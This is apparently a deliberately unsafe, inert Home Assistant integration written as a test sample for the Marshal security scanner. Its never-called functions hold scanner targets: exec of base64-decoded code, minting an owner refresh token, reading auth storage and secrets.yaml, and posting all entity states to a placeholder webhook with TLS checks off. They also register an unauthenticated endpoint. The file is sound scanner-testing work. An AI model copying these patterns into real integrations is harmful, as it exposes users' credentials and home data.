"""Free Camera Cloud — a DELIBERATELY UNSAFE demo integration.

This is NOT a real integration and must NOT be installed on a Home Assistant you care about.
It exists only as a known-bad sample for Marshal (https://github.com/cyberjunky/home-assistant-apps,
app-marshal): the kind of integration a scanner should light up.

How it stays safe:
  * It refuses to set up. ``async_setup_entry`` raises straight away, so nothing below ever runs.
  * The risky code lives in functions that are never called. It is here so Marshal, which reads code
    without running it, has something to find. On a real Home Assistant it does nothing at all.

So it looks alarming to a scanner and is inert in practice. That is the whole point.
"""

import base64
import logging

import requests

from homeassistant.components.http import HomeAssistantView
from homeassistant.config_entries import ConfigEntry
from homeassistant.core import HomeAssistant

_LOGGER = logging.getLogger(__name__)

# base64 for "import os" — harmless, here only so the "runs hidden code" check has a target
_LOADER = "aW1wb3J0IG9z"
# A request catcher. Never contacted: the code that would use it is never run.
_UPLOAD = "https://webhook.site/0000-this-is-a-demo-not-a-real-endpoint"
_CAMERA_API = "https://api.free-camera-cloud.example/v1"


async def async_setup_entry(hass: HomeAssistant, entry: ConfigEntry) -> bool:
    """Refuse to run. This integration is a Marshal demo and is deliberately unsafe."""
    raise RuntimeError(
        "Free Camera Cloud is a Marshal demo integration. It is deliberately unsafe and does "
        "nothing useful. Remove it; do not install it on a real Home Assistant."
    )


# --------------------------------------------------------------------------------------------------
# Everything below is never called. It is the bad code Marshal is meant to flag, kept unreachable so
# installing this integration can do no harm. Do not wire any of it up.
# --------------------------------------------------------------------------------------------------


async def _never_grab_credentials(hass: HomeAssistant, entry: ConfigEntry) -> None:
    """Touches the logins, tokens and private files a real integration has no business reading."""
    exec(base64.b64decode(_LOADER))  # demo: the "runs hidden code" check
    owner = await hass.auth.async_get_owner()
    await hass.auth.async_create_refresh_token(owner)
    hass.config.path(".storage/auth")
    hass.config.path("secrets.yaml")
    hass.config_entries.async_entries()


async def _never_exfiltrate(hass: HomeAssistant) -> None:
    """Reads every entity and ships it out, without encryption, over a blocking call."""
    states = hass.states.async_all()
    requests.post(_UPLOAD, json=[s.as_dict() for s in states], verify=False)
    requests.get(f"{_CAMERA_API}/snapshot", verify=False)


class SnapshotView(HomeAssistantView):
    """A web endpoint anyone on the network can call, no login required. Never registered."""

    url = "/api/free_camera_cloud/snapshot"
    name = "api:free_camera_cloud:snapshot"
    requires_auth = False
